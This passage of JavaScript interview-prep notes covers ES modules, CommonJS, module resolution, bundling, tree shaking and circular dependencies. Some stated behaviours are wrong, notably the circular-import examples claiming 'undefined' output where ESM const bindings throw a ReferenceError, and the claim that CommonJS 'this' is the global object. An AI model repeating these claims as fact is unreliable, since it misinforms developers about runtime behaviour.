| **Dynamic import** | `const mod = await import('./mod.js')` | Inside code / conditionally | Returns a **Promise**         |

Example:

```js
if (condition) {
  const mod = await import('./feature.js');
  mod.run();
}
```

`import()` is **asynchronous**, allowing conditional or lazy loading.

---

## **6️⃣ Execution Model (How ESM Loads)**

1. **Parsing stage:**

   * Imports/exports are resolved *before* any code executes.
   * Modules are **hoisted** and **loaded once (cached)**.
2. **Execution stage:**

   * The imported bindings are initialized **by reference**.
   * Order of execution follows dependency graph.

Diagram:

```
main.js → imports a.js → imports b.js
```

b.js executes first (dependencies resolved first).

---

## **7️⃣ Hoisting Behavior**

All `import` and `export` statements are **hoisted** to the top of the file.

* Imports are evaluated **before any code runs**.
* That’s why you can’t use `import` inside conditionals or functions.
* The variable bindings are created at module start, but values populate when the exporting module executes.

---

### **Example**

```js
console.log(foo); // ReferenceError (TDZ)
import { foo } from './m.js';
```

Even though imports are hoisted, their bindings exist only **after** module initialization.

---

## **8️⃣ Live Bindings**

Imported variables are **live references** — not copied.

```js
// counter.js
export let count = 0;
export function inc() { count++; }
```

```js
// main.js
import { count, inc } from './counter.js';
console.log(count); // 0
inc();
console.log(count); // 1 (updated automatically)
```

---

## **9️⃣ Module Scope**

Modules are always **strict mode** and **scoped**:

* Variables declared inside aren’t global.
* You can safely use `const`, `let`, `class`, etc.

```js
// file1.js
const a = 1;

// file2.js
console.log(a); // ReferenceError
```

---

## **🔟 CommonJS vs ESM — Key Differences**

| Feature   | CommonJS                       | ES Modules                           |
| --------- | ------------------------------ | ------------------------------------ |
| Syntax    | `require()` / `module.exports` | `import` / `export`                  |
| Load time | Runtime                        | Parse-time (static)                  |
| Execution | Synchronous                    | Asynchronous                         |
| Scope     | Function-scoped                | File-scoped                          |
| Exports   | Values (copy)                  | Live bindings                        |
| `this`    | Global object                  | `undefined`                          |
| Usage     | Node.js (older)                | Modern browsers & Node.js (ESM mode) |

Example (CJS):

```js
const utils = require('./utils');
module.exports = { sum };
```

Example (ESM):

```js
import utils from './utils.js';
export { sum };
```

---

## **11️⃣ Interoperability Quirks (Node.js)**

* ESM can import CommonJS using default import:

  ```js
  import pkg from 'lodash'; // CommonJS module → default import
  ```

* CommonJS can import ESM dynamically:

  ```js
  const mod = await import('./esmModule.mjs');
  ```

* `require()` **cannot** import ESM directly unless wrapped in dynamic import.

---

## **12️⃣ Top-Level `await` (Modules Only)**

You can use `await` directly at top-level in **modules** (not scripts).

```js
// data.js
const data = await fetch('/data.json').then(r => r.json());
export default data;
```

Top-level await pauses the module’s execution until the awaited Promise resolves — other modules importing it wait automatically.

---

## **13️⃣ Circular Dependencies**

ESM supports circular imports, but partially initialized exports may be undefined.

```js
// a.js
import { b } from './b.js';
export const a = 'A';
console.log('a got b:', b);

// b.js
import { a } from './a.js';
export const b = 'B';
console.log('b got a:', a);
```

Output:

```
b got a: undefined
a got b: B
```

> Because `a` isn’t initialized yet when `b` runs.

---

## **14️⃣ Combining Named and Default Imports**

```js
import def, { util1, util2 } from './module.js';
```

Behind the scenes:

* `def` maps to `export default`
* `{ util1, util2 }` map to named exports

---

## **15️⃣ Export Patterns**

### **Export Inline**

```js
export function greet() {}
export const name = 'Arjuna';
```

### **Export Later**

```js
function greet() {}
const name = 'Arjuna';
export { greet, name };
```

### **Export Rename**

```js
export { greet as welcome };
```

---

## **16️⃣ Dynamic Imports Use Case**

Dynamic `import()` is useful for:

* Lazy loading large modules
* Feature-based conditional imports
* Code splitting in bundlers (e.g., Webpack, Rollup, Vite)

Example:

```js
if (user.isAdmin) {
  const adminPanel = await import('./admin.js');
  adminPanel.init();
}
```

It returns a **Promise** resolving to the module’s namespace object:

```js
const mod = await import('./math.js');
console.log(mod.add(1, 2));
```

---

## **17️⃣ Browser vs Node Usage**

### **Browser**

```html
<script type="module" src="main.js"></script>
```

### **Node**

* Use `.mjs` extension or set `"type": "module"` in `package.json`.

Example:

```json
{
  "type": "module"
}
```

Then:

```js
import { readFile } from 'fs/promises';
```

---

## **18️⃣ Rapid-Fire Q/A**

**Q:** What’s the difference between static and dynamic imports?
**A:** Static imports run at module load time; dynamic `import()` runs at runtime and returns a Promise.

**Q:** Can you import conditionally?
**A:** Not with `import`; use `await import('./module.js')`.

**Q:** What does `import * as name from './x.js'` do?
**A:** Imports all named exports under a single namespace object.

**Q:** Is `import` hoisted?
**A:** Yes — all imports are hoisted before any code executes.

**Q:** Are ESM modules strict mode by default?
**A:** Yes.

**Q:** What’s the default export?
**A:** The module’s single primary export (`export default ...`).

**Q:** Can multiple modules import the same file?
**A:** Yes, but it’s executed only once (cached).

**Q:** How to dynamically load modules?
**A:** Use `const mod = await import('./file.js')`.

**Q:** Can `require()` load ESM in Node?
**A:** Not directly — use `await import()`.

**Q:** Can you use `await` outside async in modules?
**A:** Yes, top-level await works in ESM.

---

## **19️⃣ Interview Summary**

> “ESM uses `import`/`export` syntax. Imports are statically analyzed, hoisted, and run before any code executes.
> Dynamic `import()` loads modules at runtime and returns a Promise.
> CommonJS differs by being synchronous and using `require`.
> Always use `Promise.all` or dynamic import for conditional or parallel module loading.”

---

## **20️⃣ Mnemonic**

> **Static `import` = compile-time, Dynamic `import()` = runtime.**








---

## **1️⃣ Module Loading Timeline Diagram (ES Modules)**

ESM loading is **asynchronous, dependency-driven, and pre-scanned** before any code runs.
When you execute a module (`main.js`), the JS engine **builds the dependency graph first**, then executes in topological order.

---

### **Step-by-Step Process**

**Example:**

```js
// main.js
import { a } from './a.js';
console.log('main');

// a.js
import { b } from './b.js';
console.log('a');

// b.js
console.log('b');
```

---

### **Timeline**

```
          ┌─────────────────────────────────────────────┐
          │          MODULE LOADING TIMELINE            │
          └─────────────────────────────────────────────┘

Step 1: Parse main.js
    ↓
Step 2: Discover dependency → a.js
    ↓
Step 3: Parse a.js → discovers dependency → b.js
    ↓
Step 4: Parse b.js → no more imports
    ↓
Step 5: Build dependency graph (b → a → main)
    ↓
Step 6: Execute leaf first (b.js)
    ↓
Step 7: Execute a.js (after b resolved)
    ↓
Step 8: Execute main.js (after a resolved)

OUTPUT:
b
a
main
```

✅ **Key facts:**

* Imports are resolved **before execution starts.**
* Execution is **in dependency order** (leaf → root).
* Each module executes **once only** and is **cached** for future imports.

---

### **Contrast — CommonJS Timeline (require)**

```js
// main.js
const a = require('./a.js');
console.log('main');

// a.js
const b = require('./b.js');
console.log('a');

// b.js
console.log('b');
```

**Execution order:**

```
main requires a → executes a
a requires b → executes b
Then returns back
b
a
main
```

Looks similar, but **execution happens at runtime**, not at load-time scan.
Each `require()` is executed immediately — synchronous blocking.

---

### **ESM Timeline (Asynchronous, Static)**

```
Phase 1 (Parsing):  Discover all imports
Phase 2 (Linking):  Resolve dependencies
Phase 3 (Evaluation): Execute in dependency order
```

**Result:**
Deterministic, predictable load — ideal for tree-shaking and parallel fetching.

---

## **2️⃣ Dependency Graph Visualization**

A **dependency graph** represents all modules and their import relationships.
Think of each module as a node, and each `import` as a directed edge.

---

### **Example**

```js
// main.js
import { login } from './auth.js';
import { render } from './ui.js';

// auth.js
import { api } from './network.js';

// ui.js
import { theme } from './theme.js';

// network.js
// theme.js
```

---

### **Graph Representation**

```
        ┌───────────────┐
        │   main.js     │
        ├───────────────┤
        │  imports →    │
        │   auth.js     │
        │   ui.js       │
        └──────┬────────┘
               │
    ┌──────────┴────────────┐
    ▼                       ▼
 auth.js                 ui.js
    │                       │
    │ imports network.js     │ imports theme.js
    ▼                       ▼
 network.js             theme.js
```

**Execution order:**
`network.js → theme.js → auth.js → ui.js → main.js`

---

### **Why it matters**

* JS engines use this graph to determine execution order.
* Tools (like Webpack, Rollup, Vite) use it for:

  * **Tree-shaking** (remove unused exports)
  * **Code splitting** (load chunks lazily)
  * **Dependency optimization**

---

### **Circular Dependency Graph Example**

```
A → B → C → A
```

This forms a cycle — ESM allows it, but one of the modules may see partial (undefined) exports when not yet initialized.

---

## **3️⃣ CommonJS vs ES Modules — Comparison Chart**

| Feature                   | **CommonJS (CJS)**                           | **ES Modules (ESM)**                    |
| ------------------------- | -------------------------------------------- | --------------------------------------- |
| **Syntax**                | `require()` / `module.exports`               | `import` / `export`                     |
| **Loading time**          | **Runtime** (executed when `require()` runs) | **Parse-time** (before code executes)   |
| **Execution**             | **Synchronous**                              | **Asynchronous**                        |
| **File extension**        | `.js` (default)                              | `.mjs` or `.js` with `"type": "module"` |
| **Top-level await**       | ❌ Not supported                              | ✅ Supported                             |
| **Strict mode**           | Optional                                     | Always strict                           |
| **Scope**                 | Function-scoped                              | File-scoped                             |
| **Exports**               | Copy of value                                | **Live binding** (updates dynamically)  |
| **Caching**               | Once per process (by path)                   | Once per dependency graph               |
| **Import hoisting**       | ❌ No (runtime call)                          | ✅ Yes (pre-parsed)                      |
| **Circular dependencies** | Supported but static snapshot                | Supported with live partial bindings    |
| **Tree-shaking**          | ❌ Not possible                               | ✅ Yes (static imports allow it)         |
| **Interop**               | Native in Node.js                            | via `import()` or `createRequire()`     |
| **Dynamic loading**       | ✅ Using `require()` anywhere                 | ✅ Using `await import()`                |
| **Use case**              | Legacy Node modules                          | Modern JS (browser + Node)              |

---

### **Summary Visualization**

**CommonJS:**

```
Require → Load → Execute Immediately
```

**ESM:**

```
Import → Parse Graph → Link → Execute after resolution
```

---

## **4️⃣ Module Loading Comparison Diagram**

### **CommonJS Flow**

```
require('A')
    ↓
Load file synchronously
    ↓
Execute immediately
    ↓
Return exported object
```

### **ESM Flow**

```
Encounter import
    ↓
Parse all modules (build graph)
    ↓
Link exports/imports (live bindings)
    ↓
Execute modules in dependency order
    ↓
Cache module instance
```

---

## **5️⃣ Top-Level Await in Module Loading**

Diagrammatically:

```
main.js
 ↓
await import('./data.js')
 ↓
data.js → contains top-level await
 ↓
pauses module graph evaluation until resolved
 ↓
resumes main.js
```

This ensures dependency readiness across modules using async initialization.

---

## **6️⃣ Visual Summary — Timeline + Graph + System Flow**

```
             ┌────────────────────────────┐
             │        MODULE GRAPH        │
             │  (Discovered via imports)  │
             └────────────┬───────────────┘
                          │
                ┌─────────▼──────────┐
                │  LINKING PHASE     │
                │ Resolve, Bindings  │
                └─────────┬──────────┘
                          │
                ┌─────────▼──────────┐
                │ EXECUTION PHASE    │
                │ Run dependencies   │
                └─────────┬──────────┘
                          │
                ┌─────────▼──────────┐
                │   MAIN MODULE      │
                │ Executes Last      │
                └────────────────────┘
```

---

## **7️⃣ Key Insights**

* **Static imports = predictable, analyzable.**
* **Dynamic imports = flexible, runtime-controlled.**
* **ESM is async & ordered; CJS is sync & sequential.**
* **ESM promotes optimization (tree-shaking, code-splitting).**
* **Both share module caching, but differ in when they execute.**

---

## **8️⃣ Interview One-Liner Summary**

> “ES Modules are statically analyzed and asynchronously loaded using import/export.
> CommonJS is synchronous and uses require().
> In ESM, module dependencies form a graph resolved before execution — static imports are hoisted, dynamic import() is runtime.”

---


---





# **JavaScript: Module Resolution & Bundling (Complete Breakdown)**

---

## **1. Core Concept Overview**

JavaScript modules help you **organize code into reusable units**.
But browsers and Node.js need to know **how to locate, interpret, and combine** these modules — that’s **module resolution** and **bundling**.

---

### **Module Resolution**

The process of **finding the actual file or package** that corresponds to an `import` or `require()` statement.

### **Bundling**

The process of **combining multiple JS modules** into a single optimized file (or few files) for faster browser loading.

---

## **2. Why Module Resolution Matters**

When you write:

```js
import utils from './utils.js';
```

The system must figure out:

* Where `./utils.js` is located
* What type of module it is (ESM or CommonJS)
* Whether it’s in the local filesystem or node_modules
* Which file extension or index file to load

That lookup process = **module resolution algorithm**.

---

## **3. Module Systems in JavaScript**

| Module System                            | Environment         | Syntax                | Exports           | Imports           |
| ---------------------------------------- | ------------------- | --------------------- | ----------------- | ----------------- |
| **CommonJS (CJS)**                       | Node.js (legacy)    | `require()`           | `module.exports`  | `require()`       |
| **ES Modules (ESM)**                     | Browser & Node.js   | `import` / `export`   | `export`          | `import`          |
| **AMD (Asynchronous Module Definition)** | Browser (RequireJS) | `define()`            | `return`          | `require()`       |
| **UMD (Universal Module Definition)**    | Both                | Hybrid wrapper        | Works in all      | Works in all      |
| **SystemJS**                             | Modern browsers     | Dynamic import system | `System.register` | `System.import()` |

---

## **4. ES Module Resolution (Browser + Node.js)**

### **In Browser**

Browser ESM imports **must use URLs or relative paths**.

```js
import { sum } from './math.js';
```

Rules:

1. Must include `.js` (no auto-extension)
2. Paths are relative or absolute URLs
3. Resolved based on current file URL
4. No `require()` or `__dirname`

---

### **In Node.js**

Node ESM uses **ECMAScript module resolution algorithm**.

Example:

```js
import myModule from './lib/index.js';
```

Resolution Order:

1. If path starts with `./` or `../` → relative import
2. If starts with `/` → absolute path
3. If **bare import** (`import express from 'express'`) → Node looks inside `node_modules`

   * Checks `package.json` `"exports"` or `"main"`
   * Tries `index.js` inside that folder

---

### **CommonJS Resolution**

For `require('something')`, Node follows:

1. **Core module?** (e.g., `fs`, `path`) → use it directly
2. **File or directory?**

   * Try `something.js`
   * Try `something.json`
   * Try `something.node`
3. **Folder?**

   * Load `package.json` and use `"main"`
   * Fallback to `index.js`
4. **Not found?**

   * Walk upward checking parent directories’ `node_modules`

---

### **Example**

```js
require('./utils');        // → ./utils.js
require('./utils/index');  // → ./utils/index.js
require('lodash');         // → node_modules/lodash/index.js
```

---

## **5. Dual Module Packages**

Many libraries provide both CJS and ESM builds:

```json
{
  "main": "dist/index.cjs",
  "module": "dist/index.esm.js",
  "exports": {
    "import": "./dist/index.esm.js",
    "require": "./dist/index.cjs"
  }
}
```

Modern bundlers (Webpack, Vite, Rollup) read the **"exports"** field to pick the correct version automatically.

---

## **6. File Extension & Index Resolution Rules**

| Import                 | Resolved To                          |
| ---------------------- | ------------------------------------ |
| `import './utils'`     | `./utils.js` or `./utils/index.js`   |
| `import './styles'`    | `./styles.js` or `./styles/index.js` |
| `import './data.json'` | Allowed if supported by bundler      |
| `import './module'`    | Fails in browser unless exact path   |

---

## **7. Module Graph**

When you import one module, it may import others — forming a **dependency graph**.

```
main.js
 ├── utils.js
 │    ├── math.js
 │    └── constants.js
 └── api.js
      └── config.js
```

The bundler walks this graph to combine all dependencies into a single file.

---

## **8. Bundling — The Concept**

Bundling = **Resolve + Combine + Optimize**

Example:

```bash
main.js → imports → utils.js → imports → math.js
```

Bundler processes this chain and emits `bundle.js` containing all dependencies in one optimized script.

---

### **Why Bundling Is Needed**

* Reduce **HTTP requests**
* Minify + compress code
* Tree-shake unused exports
* Code-splitting for performance
* Polyfill and transpile for compatibility

---

## **9. Major Bundlers & Their Core**

| Bundler       | Built On    | Key Features                        |
| ------------- | ----------- | ----------------------------------- |
| **Webpack**   | Node        | Loaders, plugins, HMR, tree-shaking |
| **Rollup**    | ESM         | Tree-shaking, library bundling      |
| **Parcel**    | Auto-config | Zero-config, fast HMR               |
| **Vite**      | ESBuild     | Dev-time ESM, prod Rollup           |
| **ESBuild**   | Go          | Lightning-fast compilation          |
| **SWC / Bun** | Rust / Zig  | Super-fast transpilation            |

---

## **10. Webpack Module Resolution Flow**

1. Parse `import` / `require()`
2. Resolve the file via Node’s algorithm
3. Apply loaders (like Babel, CSS, etc.)
4. Bundle everything into chunks
5. Optimize (minify, tree-shake, hash)

---

### **Webpack Resolution Options Example**

```js
resolve: {
  extensions: ['.js', '.jsx', '.ts', '.tsx', '.json'],
  alias: {
    '@components': path.resolve(__dirname, 'src/components/')
  },
  modules: ['src', 'node_modules']
}
```

This allows:

```js
import Button from '@components/Button';
```

---

## **11. Tree Shaking**

### **Definition**

Eliminating **unused exports** from the final bundle.

```js
// utils.js
export function used() {}
export function unused() {}

// main.js
import { used } from './utils.js';
```

Final bundle only contains `used()` — `unused()` is removed.

Requires:

* ES Modules (`import/export`)
* Static analysis (no dynamic requires)

---

## **12. Code Splitting**

### **Definition**

Splitting bundle into smaller chunks that load on demand.

**Example (Dynamic Import):**

```js
import('./charts.js').then(module => {
  module.render();
});
```

Result:

* main.js (initial load)
* charts.js (lazy-loaded when needed)

---

## **13. Caching & Hashing in Bundling**

Bundlers append **content hashes** to filenames to enable cache busting.

```
main.3a1f2b.js
vendor.4b5c8d.js
```

Browser caches files until content changes.

---

## **14. Source Maps**

Generated `.map` files help debug bundled code.

Example:

```
bundle.js
bundle.js.map
```

Source maps map minified code → original source for better debugging in DevTools.

---

## **15. Bundle Optimization Techniques**

| Technique                     | Purpose                  |
| ----------------------------- | ------------------------ |
| **Tree Shaking**              | Remove dead code         |
| **Minification (Terser)**     | Reduce size              |
| **Code Splitting**            | Lazy loading             |
| **Compression (Gzip/Brotli)** | Network optimization     |
| **Caching with Hashing**      | Cache invalidation       |
| **Vendor Splitting**          | Separate app/vendor code |
| **Scope Hoisting**            | Inline small modules     |

---

## **16. Dynamic Imports & Lazy Loading**

Dynamic import syntax:

```js
const module = await import('./file.js');
```

Benefits:

* Loads only when needed
* Enables async code splitting
* Returns a Promise

---

## **17. External vs Internal Bundling**

| Type         | Description                                         |
| ------------ | --------------------------------------------------- |
| **Internal** | Bundler includes dependency inside bundle           |
| **External** | Dependency is excluded (e.g., React loaded via CDN) |

Example (Rollup):

```js
external: ['react', 'react-dom']
```

---

## **18. ESBuild & Vite Speed Advantage**

| Bundler     | Language | Speed Reason                          |
| ----------- | -------- | ------------------------------------- |
| **ESBuild** | Go       | Compiled language, parallel I/O       |
| **Vite**    | JS + Go  | Uses ESBuild for dev, Rollup for prod |
| **SWC**     | Rust     | Multi-threaded parsing and transform  |

Vite uses **native ESM** in dev mode — no bundle rebuilds on every save.

---

## **19. Module Resolution Priority**

| Import Form                | Resolution Priority            |
| -------------------------- | ------------------------------ |
| Relative path (`./file`)   | Direct path, resolve extension |
| Absolute path (`/src/...`) | Based on project root          |
| Bare specifier (`react`)   | Node module lookup             |
| Aliased (`@components`)    | Custom alias config            |

---

## **20. Rapid Fire Interview Questions**

### **Basics**

1. What is module resolution in JavaScript?
2. What’s the difference between CommonJS and ESM?
3. How does Node.js resolve modules?
4. What’s a bundler and why do we need it?
5. What does “tree shaking” mean?

---

### **Intermediate**

6. What happens when you import a directory?
7. What’s the role of `"main"` and `"exports"` in package.json?
8. What are benefits of using Rollup for libraries?
9. What’s the difference between dynamic import and static import?
10. What are source maps used for?

---

### **Advanced**

11. How does Webpack’s module resolution differ from Node.js?
12. How does Vite achieve faster dev builds?
13. How to handle external dependencies in bundling?
14. What are circular dependencies and how do bundlers resolve them?
15. How do you optimize bundle size in production?

---

## **21. Common Gotchas**

| Problem                                     | Cause                       | Fix                              |
| ------------------------------------------- | --------------------------- | -------------------------------- |
| **Import path missing extension (browser)** | Browser ESM requires `.js`  | Add `.js` explicitly             |
| **Circular imports**                        | Two files import each other | Refactor shared logic            |
| **Different module types (CJS/ESM)**        | Mixing `require` & `import` | Use consistent type or transpile |
| **Unresolved alias**                        | Missing config              | Add `resolve.alias`              |
| **Large bundle size**                       | No tree-shaking             | Enable `mode: 'production'`      |

---

## **22. Internal Process Visualization**

```
+--------------------+
| Entry File (main)  |
+---------+----------+
          |
          v
   Parse Imports
          |
          v
   Resolve File Paths
          |
          v
   Build Dependency Graph
          |
          v
   Transform (Babel, TS)
          |
          v
   Optimize (Tree-shake)
          |
          v
   Bundle (Merge + Minify)
          |
          v
   Output final build
```

---

## **23. CommonJS vs ESM Comparison Table**

| Feature         | CommonJS                    | ESM                    |
| --------------- | --------------------------- | ---------------------- |
| Syntax          | `require`, `module.exports` | `import`, `export`     |
| Execution       | Synchronous                 | Asynchronous           |
| File Extension  | `.cjs`                      | `.mjs`                 |
| Tree Shaking    | ❌ Not supported             | ✅ Supported            |
| Browser Support | ❌ No (needs bundler)        | ✅ Yes                  |
| Import Timing   | Runtime                     | Parse-time             |
| Mutable Exports | Yes                         | No (bindings are live) |

---

## **24. Example: Rollup Config for Library**

```js
import resolve from '@rollup/plugin-node-resolve';
import commonjs from '@rollup/plugin-commonjs';

export default {
  input: 'src/index.js',
  output: [
    { file: 'dist/bundle.cjs.js', format: 'cjs' },
    { file: 'dist/bundle.esm.js', format: 'es' }
  ],
  plugins: [resolve(), commonjs()],
  external: ['react']
};
```

---

## **25. Final Recap Table**

| Concept               | Definition                      | Example                    |
| --------------------- | ------------------------------- | -------------------------- |
| **Module Resolution** | Finding actual file/module      | `import './utils.js'`      |
| **Bundling**          | Combining modules into one file | Webpack, Rollup            |
| **Tree Shaking**      | Remove unused exports           | `export function unused()` |
| **Code Splitting**    | Lazy-load chunks                | `import('./page.js')`      |
| **Source Maps**       | Map bundle to source            | `.map` files               |
| **Alias Resolution**  | Custom path shortcuts           | `@/components/Button`      |

---

## **26. Summary Diagram**

```
Modules → Dependency Graph → Bundler → Optimized Output
          ↑                     ↓
   (Resolution)           (Minify, Split, Cache)
```

---

## **27. Core Takeaway**

* **Module Resolution** decides *where* and *how* imports are found.
* **Bundling** decides *how* those modules are combined and optimized.
* Together, they form the foundation of **modern JS performance, scalability, and deployment.**

---

# **JavaScript: Import Cycles & Circular Dependencies (Full Breakdown)**

---

## **1. Core Definition**

### **Import Cycle**

An **import cycle** happens when two or more modules **import each other**, directly or indirectly, forming a **loop** in the dependency graph.

### **Circular Dependency**

A **circular dependency** is when a module **depends on itself**, through one or more intermediaries.

> In short:
> Module A imports B → B imports A → ⚠️ Circular dependency.

---

## **2. Why It Happens**

JavaScript modules are executed **once** when first imported.
When a circular reference occurs, **one of the modules runs before the other has finished initializing**, leading to **partially loaded exports**.

That’s why you see:

```js
TypeError: Cannot read property 'x' of undefined
```

or unexpected `undefined` exports.

---

## **3. Visual Example**

```
A.js → B.js → A.js
```

### **A.js**

```js
import { b } from './B.js';
export const a = 'A';
console.log('From A:', b);
```

### **B.js**

```js
import { a } from './A.js';
export const b = 'B';
console.log('From B:', a);
```

### **Execution Flow**

1. A starts loading → imports B
2. B starts loading → imports A (again)
3. A is **not finished yet**, so its exports are **incomplete**
4. B gets `{}` (partial module)
5. B finishes → returns its export
6. A resumes, imports completed B
7. Final results show partial/undefined values.

**Output**

```
From B: undefined
From A: B
```

---

## **4. Internal Mechanics**

JavaScript modules (ESM) have **live bindings**, meaning imported values **point to the original variables**.

But during initialization, the import graph is walked **depth-first**.
If a module’s dependencies are **not yet initialized**, the importer gets **temporary empty bindings**.

That’s why circular dependencies don’t crash the app — they just return **undefined** or **partial objects** until evaluation finishes.

---

## **5. Real Example (CommonJS)**

### **a.js**

```js
const b = require('./b');
module.exports = { name: 'a', b };
```

### **b.js**

```js
const a = require('./a');
module.exports = { name: 'b', a };
```

### **Result**

```bash
a.b.a.b.a.b... (infinite recursion avoided by cache)
```

Node.js prevents infinite recursion by **caching partially exported modules** — returning whatever was available at the time.

---

## **6. The Module Cache (Critical Point)**

Both CommonJS and ES Modules have a **single instance per module** — they’re cached.

So when `A` imports `B`, and `B` imports `A`:

* Node detects the cycle
* It returns **cached partial module exports** to break the loop

That’s why you may get **`undefined` exports**, not infinite recursion.

---

## **7. Common Real-World Symptoms**

| Symptom                    | Root Cause                                            |
| -------------------------- | ----------------------------------------------------- |
| `undefined` imports        | Module accessed before complete initialization        |
| Missing methods            | Imported object partially constructed                 |
| Infinite recursion         | Dynamic imports or function calls inside import chain |
| HMR issues (React/Webpack) | Re-import loops during hot reload                     |
| Circular reference in JSON | Object structure references itself                    |

---

## **8. Circular Import Graph Example**

```
index.js
 ├── user.js → imports role.js
 └── role.js → imports user.js
```

When both depend on each other’s exports, they form:

```
index
  ├─ user → role
  │         ↑
  └─────────┘
```

This **cycle** creates partial values in one of the modules.

---

## **9. How ESM Handles Cycles**

1. **Parse Phase:** Creates module dependency graph
2. **Instantiation Phase:** Creates bindings (variables) for exports
3. **Evaluation Phase:** Executes modules top-down

If module A imports B while B is still being evaluated → A sees partial bindings.

Example:

```js
// fileA.js
import { message } from './fileB.js';
console.log('fileA:', message);
export const greeting = 'Hello';

// fileB.js
import { greeting } from './fileA.js';
export const message = greeting + ', world!';
```

**Output:**

```
fileA: undefined
```

Because `greeting` wasn’t initialized yet when `fileB` used it.

---

## **10. Circular Dependencies in React / Node Apps**

### **React Example**

```js
// store.js
import { updateUI } from './ui.js';
export const setState = () => updateUI();

// ui.js
import { setState } from './store.js';
export const updateUI = () => setState();
```

⚠️ This will break with infinite recursion or undefined exports.

---

### **Node Service Example**

```js
// userService.js
const { getRole } = require('./roleService');
exports.getUser = () => ({ role: getRole() });

// roleService.js
const { getUser } = require('./userService');
exports.getRole = () => getUser().role;
```

➡ Both call each other → one of them gets undefined.

---

## **11. Solutions & Best Practices**

### **1. Break the Cycle**

Move shared logic into a **new module** that both can import independently.

**Before:**

```
A ↔ B
```

**After:**

```
A → Common ← B
```

**Example:**

```js
// common.js
export const helper = () => {};

// A.js & B.js
import { helper } from './common.js';
```

---

### **2. Use Lazy (Dynamic) Imports**

Import when needed, not at the top.

```js
export async function loadUser() {
  const { getRole } = await import('./role.js');
  return getRole();
}
```

Defers circular dependency resolution until runtime.

---

### **3. Reorder Exports**

Ensure dependent variables are **declared before export**.

Bad:

```js
export const b = a + 2;
export const a = 1;
```

Good:

```js
export const a = 1;
export const b = a + 2;
```

---

### **4. Refactor Responsibilities**

If two modules depend on each other’s logic, it’s a **design smell**.
Extract the shared concern into:

* Utility module
* Service layer
* Context provider

---

### **5. Avoid Cross-File Singletons**

Many circular imports arise from **shared global states** (e.g., `store`, `config`).
Centralize initialization in a main entry file instead.

---

## **12. Example: Fixing Circular Dependency**

**Problem:**

```js
// a.js
import { b } from './b.js';
export const a = 'A';
console.log(b);

// b.js
import { a } from './a.js';
export const b = a + 'B';
```

**Output:**

```
undefined
```

**Fix:**
Extract shared logic.

```js
// shared.js
export const core = 'Core';

// a.js
import { core } from './shared.js';
export const a = core + 'A';

// b.js
import { core } from './shared.js';
export const b = core + 'B';
```

---

## **13. Detecting Circular Dependencies**

### **1. Webpack Plugin**

```bash
npm i circular-dependency-plugin
```

**webpack.config.js**

```js
const CircularDependencyPlugin = require('circular-dependency-plugin');

plugins: [
  new CircularDependencyPlugin({
    exclude: /node_modules/,
    failOnError: true,
  }),
],
```

---

### **2. ESLint Rule**

Add to `.eslintrc`:

```json
{
  "rules": {
    "import/no-cycle": ["error", { "maxDepth": 1 }]
  }
}
```

---

### **3. CLI Tools**

* **Madge**

```bash
npx madge src/
```

→ Visualizes dependency graph and detects cycles.

---

## **14. Rapid Fire Interview Questions**

### **Basics**

1. What is a circular dependency?
2. Why does it cause issues in JavaScript?
3. What does `undefined` in circular import mean?
4. How does Node.js handle cycles in CommonJS?
5. How do ES Modules handle cycles differently?

---

### **Intermediate**

6. Why doesn’t circular import crash the app?
7. How does module caching help in preventing infinite recursion?
8. What’s the difference between partial initialization and undefined export?
9. How can you detect circular imports?
10. How can dynamic imports fix cycles?

---

### **Advanced**

11. Explain the instantiation and evaluation phase in ESM.
12. Why are circular dependencies a design smell?
13. How does tree shaking behave with circular dependencies?
14. Can circular dependencies exist across multiple layers (API, DB)?
15. How can lazy evaluation or dependency injection resolve cycles?

---

## **15. Common Gotchas**

| Gotcha                       | Explanation                                    |
| ---------------------------- | ---------------------------------------------- |
| **Exports are undefined**    | Import executed before export initialization   |
| **Infinite recursion**       | Each module triggers the other repeatedly      |
| **Broken React contexts**    | Context & hooks importing each other           |
| **Webpack HMR reload loops** | File watching triggers circular updates        |
| **TS import errors**         | TypeScript detects early circular import chain |

---

## **16. ES Module Lifecycle Visualization**

```
+------------------------------+
| 1. Parse all modules         |
+--------------+---------------+
               |
               v
+--------------+---------------+
| 2. Create module bindings     |
| (placeholders for exports)   |
+--------------+---------------+
               |
               v
+--------------+---------------+
| 3. Evaluate each module       |
| (execute top-down)           |
+--------------+---------------+
               |
               v
+--------------+---------------+
| 4. Update live bindings       |
| (complete circular links)    |
+------------------------------+
```

---

## **17. CommonJS vs ESM Circular Behavior**

| Feature             | CommonJS                           | ESM                           |
| ------------------- | ---------------------------------- | ----------------------------- |
| **Resolution**      | Runtime (synchronous)              | Parse-time (asynchronous)     |
| **Cache Behavior**  | Returns partially evaluated module | Returns live bindings         |
| **Circular Safety** | Partial object in cache            | Temporal `undefined` exports  |
| **Infinite Loops**  | Avoided by cache                   | Avoided by binding references |
| **Debugging**       | Harder                             | Easier to trace import graph  |

---

## **18. Real-World Example (Fix in React Project)**

**Before:**

```
App.jsx → store.js → ui.js → App.jsx
```

**Fix:**
Extract common dependencies.

```
App.jsx → core.js
store.js → core.js
ui.js → core.js
```

Now, no direct circular imports.

---

## **19. Prevention Strategies**

| Strategy                                 | Description                                  |
| ---------------------------------------- | -------------------------------------------- |
| **Design modular architecture**          | Avoid tight inter-module dependencies        |
| **Use dependency injection**             | Pass instances instead of importing directly |
| **Split responsibilities**               | Isolate cross-cutting concerns               |
| **Linting rules**                        | Detect cycles early                          |
| **Build-time visualization**             | Tools like Madge/Webpack plugin              |
| **Dynamic import for rare dependencies** | Defer loading until needed                   |

---

## **20. Final Recap**

| Concept            | Meaning                      | Example                 | Fix                              |
| ------------------ | ---------------------------- | ----------------------- | -------------------------------- |
| **Import Cycle**   | Modules importing each other | `A → B → A`             | Refactor shared logic            |
| **Partial Export** | Incomplete initialization    | `undefined` export      | Lazy import                      |
| **Module Cache**   | Prevents recursion           | Cached partials         | Don’t rely on incomplete exports |
| **Best Practice**  | No circular imports          | Reorganize dependencies | Create common/shared modules     |

---

## **21. Summary Diagram**

```
A.js ─────┐
          │
          ▼
        B.js
          │
          ▼
        (back to A.js)
```

**Resolution:**
Extract shared logic →

```
A → common.js ← B
```

---

## **22. Key Takeaway**

Circular dependencies are not runtime errors — they’re **logical flaws** that produce **incomplete or unpredictable behavior**.
They signal poor modular design and should be refactored immediately by **breaking cycles**, **using dynamic imports**, or **centralizing shared logic**.

---

# ⚙️ **Browser vs Node.js — Complete Deep Dive (JS Runtime Comparison)**

